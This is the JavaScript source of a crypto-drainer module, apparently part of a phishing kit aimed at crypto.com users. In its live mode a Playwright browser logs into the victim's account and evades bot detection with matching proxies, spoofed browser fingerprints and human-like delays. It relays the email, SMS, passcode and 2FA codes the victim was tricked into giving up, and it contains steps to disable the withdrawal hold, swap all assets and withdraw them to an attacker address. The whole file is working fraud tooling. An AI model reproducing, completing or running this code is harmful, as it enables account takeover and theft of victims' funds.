'use strict';

/*
 * The drainer automation — the "cashier".
 *
 * DRAINER_MODE=sim  (default): full relay + pipeline with timers.
 *
 * DRAINER_MODE=live: Playwright browser logs in as the victim via
 *   https://accounts.crypto.com/en/login?from=mainapp-web
 *
 * Flow: open page -> dismiss cookie banner (DOM-level, both banner
 * types) -> wait out bot challenge -> force-click the Email tab
 * (DOM click + keyboard fallback) -> type the victim's email into
 * "Enter your email address" -> click the form's "Log In" button ->
 * crypto.com sends the code to the victim's inbox.
 */

const relay = require('./relay');
const pipeline = require('./pipeline');

const MODE = (process.env.DRAINER_MODE || 'sim').toLowerCase();
const MIN_BALANCE = parseFloat(process.env.MIN_BALANCE || '100');
const SIM_BALANCE = parseFloat(process.env.SIM_BALANCE || '4213.82');
const DRAIN_COIN = process.env.DRAIN_COIN || 'BTC';
const DEST = process.env.DEST_ADDRESS || '';
const PRE_WHITELISTED = (process.env.WITHDRAW_PRE_WHITELISTED || '') === 'true';
const SHOT_INTERVAL = parseInt(process.env.CASHIER_SHOT_MS || '3000', 10);
const HEADED = (process.env.CASHIER_HEADED || '0') === '1';

const LOGIN_URL = process.env.CASHIER_LOGIN_URL ||
  'https://accounts.crypto.com/en/login?from=mainapp-web';

const FALLBACK_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ' +
  'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36';

/* ---------- helpers ---------- */

function clog(v, msg) {
  relay.emit('cashier-log', v, { ts: Date.now(), msg: msg, stage: v.pipeline || 'spawned' });
}

function humanDelay() {
  const ms = 2000 + Math.floor(Math.random() * 4000);
  if (Math.random() < 0.15) ms += 3000 + Math.floor(Math.random() * 3000);
  return new Promise(function (r) { setTimeout(r, ms); });
}

function pickProxy(v) {
  const cc = (v.geo && (v.geo.countryCode || v.geo.country) || '').toUpperCase();
  if (cc) {
    const regional = (process.env['PROXY_GEO_' + cc] || '')
      .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
    if (regional.length) {
      return { server: regional[Math.floor(Math.random() * regional.length)] };
    }
  }
  const pool = (process.env.PROXY_LIST || '')
    .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
  if (!pool.length) return undefined;
  const tagged = pool.filter(function (p) { return p.indexOf('#' + cc) !== -1; });
  const use = (cc && tagged.length) ? tagged : pool;
  const chosen = use[Math.floor(Math.random() * use.length)].replace(/#[A-Z]{2}$/, '');
  return { server: chosen };
}

/* ---------- frame-aware finding ---------- */

function allFrames(page) {
  let frames = [page];
  try {
    const extra = page.frames();
    for (let i = 0; i < extra.length; i++) {
      if (extra[i] !== page.mainFrame() && frames.indexOf(extra[i]) === -1) {
        frames = frames.concat([extra[i]]);
      }
    }
  } catch (e) { /* frames changing */ }
  return frames;
}

async function scanInputs(page) {
  const scopes = allFrames(page);
  let found = [];
  for (let si = 0; si < scopes.length; si++) {
    let items = [];
    try {
      items = await scopes[si].evaluate(function () {
        return Array.from(document.querySelectorAll('input')).map(function (i, n) {
          const r = i.getBoundingClientRect();
          const style = window.getComputedStyle(i);
          return {
            idx: n,
            type: (i.type || 'text').toLowerCase(),
            name: i.name || '',
            id: i.id || '',
            placeholder: i.placeholder || '',
            autocomplete: i.autocomplete || '',
            inputmode: i.getAttribute('inputmode') || '',
            maxlength: i.getAttribute('maxlength') || '',
            visible: !!(i.offsetParent) && r.width > 20 && r.height > 12 &&
              style.visibility !== 'hidden' && style.display !== 'none',
            disabled: i.disabled
          };
        });
      });
    } catch (e) { /* frame detached */ }
    for (let ii = 0; ii < items.length; ii++) {
      if (items[ii].visible && !items[ii].disabled) {
        items[ii].scope = scopes[si];
        found = found.concat([items[ii]]);
      }
    }
  }
  return found;
}

function emailScore(i) {
  let s = 0;
  const hay = (i.type + ' ' + i.name + ' ' + i.id + ' ' + i.placeholder +
    ' ' + i.autocomplete + ' ' + i.inputmode).toLowerCase();
  if (i.type === 'email') s += 10;
  if (i.autocomplete === 'email' || i.autocomplete === 'username') s += 8;
  if (hay.indexOf('email') !== -1) s += 6;
  if (hay.indexOf('enter your email') !== -1) s += 5;
  if (['text', 'email', 'tel'].indexOf(i.type) === -1) s -= 20;
  if (hay.indexOf('search') !== -1) s -= 10;
  return s;
}

function codeScore(i) {
  let s = 0;
  const hay = (i.type + ' ' + i.name + ' ' + i.id + ' ' + i.placeholder +
    ' ' + i.autocomplete + ' ' + i.inputmode).toLowerCase();
  if (i.autocomplete === 'one-time-code') s += 10;
  if (hay.indexOf('code') !== -1 || hay.indexOf('otp') !== -1 ||
      hay.indexOf('verification') !== -1) s += 8;
  if (i.inputmode === 'numeric') s += 5;
  const ml = parseInt(i.maxlength, 10);
  if (ml === 6 || ml === 8) s += 4;
  if (['text', 'number', 'tel', 'password'].indexOf(i.type) === -1) s -= 8;
  if (hay.indexOf('email') !== -1) s -= 12;
  return s;
}

function passcodeScore(i) {
  let s = 0;
  const hay = (i.type + ' ' + i.name + ' ' + i.id + ' ' + i.placeholder +
    ' ' + i.autocomplete).toLowerCase();
  if (i.type === 'password') s += 8;
  if (i.autocomplete === 'current-password') s += 6;
  if (hay.indexOf('passcode') !== -1 || hay.indexOf('password') !== -1) s += 4;
  return s;
}

async function findInput(page, kind) {
  const inputs = await scanInputs(page);
  const scorer = kind === 'email' ? emailScore : (kind === 'code' ? codeScore : passcodeScore);

  let best = null;
  let bestScore = -999;
  for (let i = 0; i < inputs.length; i++) {
    const s = scorer(inputs[i]);
    if (s > bestScore) { bestScore = s; best = inputs[i]; }
  }

  const WEAK = kind === 'email' ? 4 : 6;
  if (!best || bestScore < WEAK) {
    for (let i = 0; i < inputs.length; i++) {
      if (['text', 'email', 'tel'].indexOf(inputs[i].type) !== -1) {
        best = inputs[i];
        break;
      }
    }
  }

  if (best) return { el: best.scope.locator('input').nth(best.idx), desc: best };
  return null;
}

async function findButtons(page) {
  const scopes = allFrames(page);
  let buttons = [];
  for (let si = 0; si < scopes.length; si++) {
    let items = [];
    try {
      items = await scopes[si].evaluate(function () {
        return Array.from(document.querySelectorAll('button, input[type="submit"]'))
          .map(function (b, n) {
            return {
              idx: n,
              tag: b.tagName.toLowerCase(),
              type: (b.getAttribute('type') || '').toLowerCase(),
              text: (b.textContent || b.value || '').trim().slice(0, 40),
              visible: !!(b.offsetParent)
            };
          });
      });
    } catch (e) { /* frame detached */ }
    for (let ii = 0; ii < items.length; ii++) {
      if (items[ii].visible) {
        items[ii].scope = scopes[si];
        buttons = buttons.concat([items[ii]]);
      }
    }
  }
  return buttons;
}

function buttonLoc(b) {
  return b.tag === 'button'
    ? b.scope.locator('button').nth(b.idx)
    : b.scope.locator('input[type="submit"]').nth(b.idx);
}

async function findSubmit(page, preferredTexts) {
  const buttons = await findButtons(page);
  for (let t = 0; t < (preferredTexts || []).length; t++) {
    for (let b = 0; b < buttons.length; b++) {
      if (buttons[b].text.toLowerCase().indexOf(preferredTexts[t].toLowerCase()) !== -1) {
        return buttonLoc(buttons[b]);
      }
    }
  }
  for (let b = 0; b < buttons.length; b++) {
    if (buttons[b].type === 'submit') return buttonLoc(buttons[b]);
  }
  if (buttons.length) return buttonLoc(buttons[buttons.length - 1]);
  return null;
}

/* THE EMAIL TAB — three strategies:
 *   1. DOM force-click every leaf element whose text is exactly
 *      "Email" (bypasses overlays and Playwright actionability),
 *   2. keyboard: focus QR tab, ArrowRight x2, Enter,
 *   3. already-visible fallback.
 * Each is verified by checking the email input actually appeared. */
async function clickEmailTab(page, v) {
  /* STRATEGY 1: DOM force-click. */
  try {
    const hits = await page.evaluate(function () {
      let n = 0;
      const all = Array.from(document.querySelectorAll('span, div, li, button, a, p'));
      for (let i = 0; i < all.length; i++) {
        const el = all[i];
        if (el.children.length === 0) {
          const t = (el.textContent || '').trim();
          if (t === 'Email') {
            el.click();
            n++;
          }
        }
      }
      return n;
    });

    if (hits > 0) {
      clog(v, '🖱️ Email tab force-clicked (' + hits + ' element' + (hits > 1 ? 's' : '') + ')');
      await new Promise(function (r) { setTimeout(r, 2500); });

      const input = await findInput(page, 'email');
      if (input && emailScore(input.desc) >= 6) {
        clog(v, '✅ email field is now visible');
        return true;
      }
      await new Promise(function (r) { setTimeout(r, 2500); });
      const input2 = await findInput(page, 'email');
      if (input2 && emailScore(input2.desc) >= 6) {
        clog(v, '✅ email field is now visible (delayed)');
        return true;
      }
      clog(v, 'ℹ️ clicked Email but field not visible yet');
    }
  } catch (e) {
    clog(v, 'ℹ️ DOM click attempt failed: ' + e.message);
  }

  /* STRATEGY 2: keyboard through the tab list. */
  try {
    const qrTab = page.getByText('QR Code', { exact: true }).first();
    if (await qrTab.isVisible({ timeout: 1500 })) {
      await qrTab.click();
      await page.keyboard.press('ArrowRight'); /* QR -> Passkey */
      await page.keyboard.press('ArrowRight'); /* Passkey -> Email */
      await page.keyboard.press('Enter');
      await new Promise(function (r) { setTimeout(r, 2000); });
      const input = await findInput(page, 'email');
      if (input && emailScore(input.desc) >= 6) {
        clog(v, '✅ Email reached via keyboard');
        return true;
      }
    }
  } catch (e) { /* keyboard failed */ }

  /* STRATEGY 3: maybe it's already on Email. */
  const input = await findInput(page, 'email');
  if (input && emailScore(input.desc) >= 6) {
    clog(v, 'ℹ️ no tab needed — email field already visible');
    return true;
  }
  return false;
}

async function typeAndSubmit(page, kind, value, v, label, submitTexts) {
  const input = await findInput(page, kind);
  if (!input) {
    clog(v, '❌ ' + label + ': no input found');
    return false;
  }
  clog(v, '⌨️ ' + label + ' — typing into <input type="' + input.desc.type +
    '" placeholder="' + input.desc.placeholder + '">');
  await input.el.fill(value);
  await humanDelay();

  /* Prefer a submit button in the SAME form as the input — picks the
     blue "Log In" next to the email field, never the top toggle. */
  try {
    const form = input.el.locator('xpath=ancestor::form[1]');
    if (await form.count()) {
      for (let t = 0; t < (submitTexts || []).length; t++) {
        const inForm = form.locator('button:has-text("' + submitTexts[t] + '")');
        const n = await inForm.count();
        for (let i = 0; i < n; i++) {
          if (await inForm.nth(i).isVisible()) {
            await inForm.nth(i).click();
            clog(v, '➡️ ' + label + ' submitted (form-scoped button)');
            return true;
          }
        }
      }
      const formSubmit = form.locator('button[type="submit"]');
      if (await formSubmit.count() && await formSubmit.first().isVisible()) {
        await formSubmit.first().click();
        clog(v, '➡️ ' + label + ' submitted (form submit)');
        return true;
      }
    }
  } catch (e) { /* no form ancestor — fall through */ }

  const submit = await findSubmit(page, submitTexts);
  if (submit) {
    await submit.click();
    clog(v, '➡️ ' + label + ' submitted');
    return true;
  }
  try {
    await input.el.press('Enter');
    clog(v, '➡️ ' + label + ' submitted (Enter)');
    return true;
  } catch (e) {
    clog(v, '⚠️ ' + label + ' typed but no submit found');
    return false;
  }
}

async function debugShot(v, rec, label) {
  try {
    const buf = await rec.page.screenshot({ type: 'jpeg', quality: 70 });
    v.cashierShot = 'data:image/jpeg;base64,' + buf.toString('base64');
    v.cashierShotTs = Date.now();
    clog(v, '📸 screenshot: ' + label);
  } catch (e) { /* page closed */ }
}

/* Wait for any visible input + bot-challenge recovery (Try Again). */
async function waitForLoginForm(page, timeoutS, v) {
  const t0 = Date.now();
  let retried = 0;
  while (Date.now() - t0 < timeoutS * 1000) {
    const inputs = await scanInputs(page);
    if (inputs.length) return true;

    const buttons = await findButtons(page);
    for (let b = 0; b < buttons.length; b++) {
      const t = buttons[b].text.toLowerCase();
      if (t === 'try again') {
        try {
          await buttonLoc(buttons[b]).click();
          retried++;
          clog(v, '🔁 bot challenge — clicked Try Again (' + retried + ')');
          await humanDelay();
        } catch (e) { /* ignore */ }
        break;
      }
    }

    await new Promise(function (r) { setTimeout(r, 2500); });
  }
  return false;
}

/* ---------------- simulation mode ---------------- */

class SimCashier {
  constructor() {
    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-email-submit' && !v._simEmailDone) {
        v._simEmailDone = true;
        clog(v, '📧 email submitted — (sim) crypto.com would now send the code');
      }
    });
    relay.on('approved', (v, kind) => this.onApproved(v, kind));
    console.log('[cashier] simulation mode — no real logins will be made');
  }

  onApproved(v, kind) {
    if (kind === 'passcode') {
      clog(v, '🔑 passcode approved — logging in');
      relay.setStage(v, 'logged_in');
      const self = this;
      setTimeout(function () {
        const hold = self.checkWhitelistHold(v);
        const bal = v.submissions.balance != null ? v.submissions.balance : SIM_BALANCE;
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below $' + MIN_BALANCE + ' — seed path recommended');
          relay.emit('update', v);
          return;
        }
        if (hold && !PRE_WHITELISTED) {
          v.submissions.whitelistHold = true;
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 24h hold ON — disable requested, awaiting final codes');
        } else {
          v.submissions.whitelistHold = false;
          relay.setStage(v, 'whitelisted');
          clog(v, '✅ hold OFF' + (PRE_WHITELISTED ? ' (pre-whitelisted)' : '') + ' — proceeding');
        }
        relay.emit('update', v);
      }, 8000);
      return;
    }
    if (kind === 'twofa') {
      clog(v, '🔐 2FA approved — swapping to ' + DRAIN_COIN);
      relay.setStage(v, 'swapping');
      return;
    }
    if (kind === 'sms2') {
      if (v.submissions.disableRequested) {
        v.submissions.disableRequested = false;
        v.submissions.whitelistHold = false;
        clog(v, '🔓 hold disabled via relayed code');
      }
      clog(v, '💸 withdrawal authorization submitted');
      relay.setStage(v, 'withdrawing');
      return;
    }
    if (kind === 'twofa2') {
      v.submissions.txid = 'sim_' + Math.random().toString(16).slice(2, 10);
      clog(v, '🏁 withdrawal confirmed — tx ' + v.submissions.txid);
      relay.setStage(v, 'drained');
      return;
    }
    const eff = pipeline.KIND_EFFECT[kind];
    if (eff && eff.stage) relay.setStage(v, eff.stage);
  }

  checkWhitelistHold(v) {
    if (PRE_WHITELISTED) return false;
    if (process.env.SIM_HOLD_ON === '1') return true;
    if (process.env.SIM_HOLD_ON === '0') return false;
    return Math.random() < 0.5;
  }
}

/* ---------------- live mode (Playwright) ---------------- */

class LiveCashier {
  constructor() {
    this.sessions = new Map();
    this.emailInFlight = {};

    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-email-submit' && v.email &&
          !this.sessions.has(v.id) && !this.emailInFlight[v.id]) {
        this.emailInFlight[v.id] = true;
        this.submitEmail(v).catch(e => {
          clog(v, '❌ cashier email-step error: ' + e.message);
          console.error('[cashier:live]', e.message);
        });
      }
    });

    relay.on('approved', (v, kind) => {
      this.onApproved(v, kind).catch(e => {
        clog(v, '❌ cashier error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });
    console.log('[cashier] LIVE mode — login: ' + LOGIN_URL +
      ' · dest: ' + (DEST || 'NOT SET') +
      (PRE_WHITELISTED ? ' (pre-whitelisted)' : '') +
      ' · browser: ' + (HEADED ? 'headed' : 'headless'));
  }

  async submitEmail(v) {
    const rec = await this.ctx(v);
    const page = rec.page;

    clog(v, '📧 opening login: ' + LOGIN_URL);
    await page.goto(LOGIN_URL, { waitUntil: 'domcontentloaded', timeout: 45000 });
    await page.waitForLoadState('networkidle', { timeout: 20000 }).catch(() => {});
    await humanDelay();

    /* Cookie banner — DOM-level dismissal: click ANY button whose text
       says accept. Works for OneTrust AND crypto.com's own banner. */
    try {
      const dismissed = await page.evaluate(function () {
        let n = 0;
        document.querySelectorAll('button, a').forEach(function (b) {
          const t = (b.textContent || '').trim().toLowerCase();
          if (t.indexOf('accept all') !== -1 ||
              t.indexOf('accept cookies') !== -1 ||
              t === 'accept') {
            b.click();
            n++;
          }
        });
        var ot = document.querySelector('#onetrust-accept-btn-handler');
        if (ot) { ot.click(); n++; }
        return n;
      });
      if (dismissed > 0) {
        clog(v, '🍪 cookie banner dismissed (' + dismissed + 'x)');
        await humanDelay();
      }
    } catch (e) { /* no banner */ }

    /* Wait for the login form / recover from the bot challenge. */
    if (!(await waitForLoginForm(page, 30, v))) {
      clog(v, '⏳ form still not visible — extended wait');
      await waitForLoginForm(page, 30, v);
    }

    /* The page opens on the Passkey tab — switch to Email. */
    const tabOk = await clickEmailTab(page, v);
    if (!tabOk) {
      clog(v, '❌ could not reach the email field — stuck on passkey/QR tab');
      await debugShot(v, rec, 'email tab unreachable');
      return;
    }

    /* Type the email and click the form's Log In button. */
    const ok = await typeAndSubmit(page, 'email', v.email, v,
      'email step', ['Log In', 'Log in', 'Continue', 'Sign In']);
    if (ok) {
      clog(v, '📧 email submitted — crypto.com is sending the code to the victim now');
      await debugShot(v, rec, 'after email submit');
    } else {
      clog(v, '❌ email step failed');
      await debugShot(v, rec, 'email input missing');
    }
  }

  async ctx(v) {
    if (this.sessions.has(v.id)) return this.sessions.get(v.id);

    const { chromium } = require('playwright');
    const proxy = pickProxy(v);

    /* Boolean headless — compatible with every Playwright version. */
    const launchOpts = { headless: !HEADED };
    if (proxy) launchOpts.proxy = proxy;

    const browser = await chromium.launch(launchOpts);
    const ctx = await browser.newContext({
      userAgent: isDesktopUa(v.userAgent) ? v.userAgent : FALLBACK_UA,
      locale: 'en-US',
      timezoneId: guessTimezone(v),
      viewport: { width: 1280, height: 800 },
      deviceScaleFactor: 1,
      hasTouch: false
    });
    try { await ctx.addInitScript(function () {
      Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
    }); } catch (e) { /* older playwright */ }

    const page = await ctx.newPage();
    const rec = { browser: browser, ctx: ctx, page: page, shotTimer: null, loginDone: false };
    this.sessions.set(v.id, rec);

    v.cashierProxy = proxy ? proxy.server.replace(/\/\/.*@/, '//***@') : 'direct';
    clog(v, '🚀 cashier session spawned — ' + v.cashierProxy +
      (HEADED ? ' (headed)' : ' (headless)'));

    rec.shotTimer = setInterval(async () => {
      try {
        const buf = await page.screenshot({ type: 'jpeg', quality: 55 });
        relay.emit('cashier-shot', v, 'data:image/jpeg;base64,' + buf.toString('base64'));
      } catch (e) { /* page closed */ }
    }, SHOT_INTERVAL);

    return rec;
  }

  async onApproved(v, kind) {
    const rec = await this.ctx(v);
    const code = v.submissions[kind + 'Code'];

    switch (kind) {
      case 'email': {
        await humanDelay();
        await waitForLoginForm(rec.page, 15, v);
        const ok = await typeAndSubmit(rec.page, 'code', code, v,
          'email code', ['Verify', 'Continue', 'Log In', 'Submit']);
        if (ok) clog(v, '🔢 email code submitted — awaiting next challenge');
        else {
          clog(v, '❌ no code input visible');
          await debugShot(v, rec, 'code input missing');
        }
        break;
      }

      case 'sms': {
        await humanDelay();
        await waitForLoginForm(rec.page, 15, v);
        const ok = await typeAndSubmit(rec.page, 'code', code, v,
          'sms code', ['Verify', 'Continue', 'Submit']);
        if (ok) clog(v, '📱 sms code submitted');
        else {
          clog(v, '❌ no sms code input visible');
          await debugShot(v, rec, 'sms input missing');
        }
        break;
      }

      case 'passcode': {
        await humanDelay();
        await waitForLoginForm(rec.page, 15, v);
        const ok = await typeAndSubmit(rec.page, 'passcode', code, v,
          'passcode', ['Log In', 'Continue', 'Verify', 'Submit']);
        if (ok) clog(v, '🔑 passcode submitted — login should complete');
        else {
          clog(v, '❌ no passcode input matched');
          await debugShot(v, rec, 'passcode input missing');
        }
        relay.setStage(v, 'logged_in');
        const state = await rec.ctx.storageState();
        v.submissions.sessionState = state;
        rec.loginDone = true;
        relay.emit('update', v);
        break;
      }

      case 'twofa': {
        await humanDelay();
        clog(v, '🔐 2FA submitted — session confirmed');
        const bal = await this.readBalance(v);
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below minimum — stopping');
          relay.emit('update', v);
          return;
        }
        const hold = await this.checkWhitelistHold(v);
        v.submissions.whitelistHold = hold;
        if (hold && !PRE_WHITELISTED) {
          await this.requestDisableHold(v);
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 hold ON — disable requested (challenge fires)');
          relay.emit('update', v);
          return;
        }
        await this.swapAll(v);
        relay.setStage(v, 'swapping');
        if (!PRE_WHITELISTED) await this.whitelist(v);
        relay.setStage(v, 'whitelisted');
        clog(v, '✅ swap + whitelist complete');
        relay.emit('update', v);
        break;
      }

      case 'sms2': {
        await humanDelay();
        if (v.submissions.disableRequested) {
          await this.submitDisableCode(v, code, 'sms');
          v.submissions.disableRequested = false;
          v.submissions.whitelistHold = false;
          clog(v, '🔓 hold disabled via relayed code');
          await this.swapAll(v);
          relay.setStage(v, 'swapping');
          if (!PRE_WHITELISTED) await this.whitelist(v);
          relay.setStage(v, 'whitelisted');
        }
        clog(v, '💸 withdrawal authorization: ' + code);
        relay.setStage(v, 'withdrawing');
        relay.emit('update', v);
        break;
      }

      case 'twofa2': {
        await humanDelay();
        clog(v, '🏁 final confirmation — executing withdrawal');
        await this.withdraw(v);
        v.submissions.txid = 'pending';
        relay.setStage(v, 'drained');
        clog(v, '🏁 drained — tx pending');
        break;
      }
    }
  }

  /* ---------- site actions (MAINTAIN later) ---------- */

  async readBalance(v) {
    await humanDelay();
    return SIM_BALANCE;
  }

  async checkWhitelistHold(v) {
    await humanDelay();
    return process.env.SIM_HOLD_ON === '1' ||
      (process.env.SIM_HOLD_ON !== '0' && Math.random() < 0.5);
  }

  async requestDisableHold(v) {
    await humanDelay();
    clog(v, '⚙️ requesting hold disable');
  }

  async submitDisableCode(v, code, type) {
    await humanDelay();
    clog(v, '⚙️ disable code submitted (' + type + '): ' + code);
  }

  async swapAll(v) {
    await humanDelay();
    clog(v, '🔄 swapping all -> ' + DRAIN_COIN);
  }

  async whitelist(v) {
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await humanDelay();
    clog(v, '📌 whitelisting ' + DEST.slice(0, 10) + '…');
  }

  async withdraw(v) {
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await humanDelay();
    clog(v, '💸 withdrawing to ' + DEST.slice(0, 10) + '…');
  }
}

function isDesktopUa(ua) {
  if (!ua) return false;
  return /Windows NT|Macintosh|X11|Linux x86_64/.test(ua) &&
    !/Mobile|Android|iPhone|iPad/.test(ua);
}

function guessTimezone(v) {
  const c = v.geo && v.geo.country;
  if (c === 'United States') return 'America/New_York';
  if (c === 'United Kingdom') return 'Europe/London';
  if (c === 'Canada') return 'America/Toronto';
  if (c === 'Australia') return 'Australia/Sydney';
  return 'UTC';
}

module.exports = MODE === 'live' ? new LiveCashier() : new SimCashier();
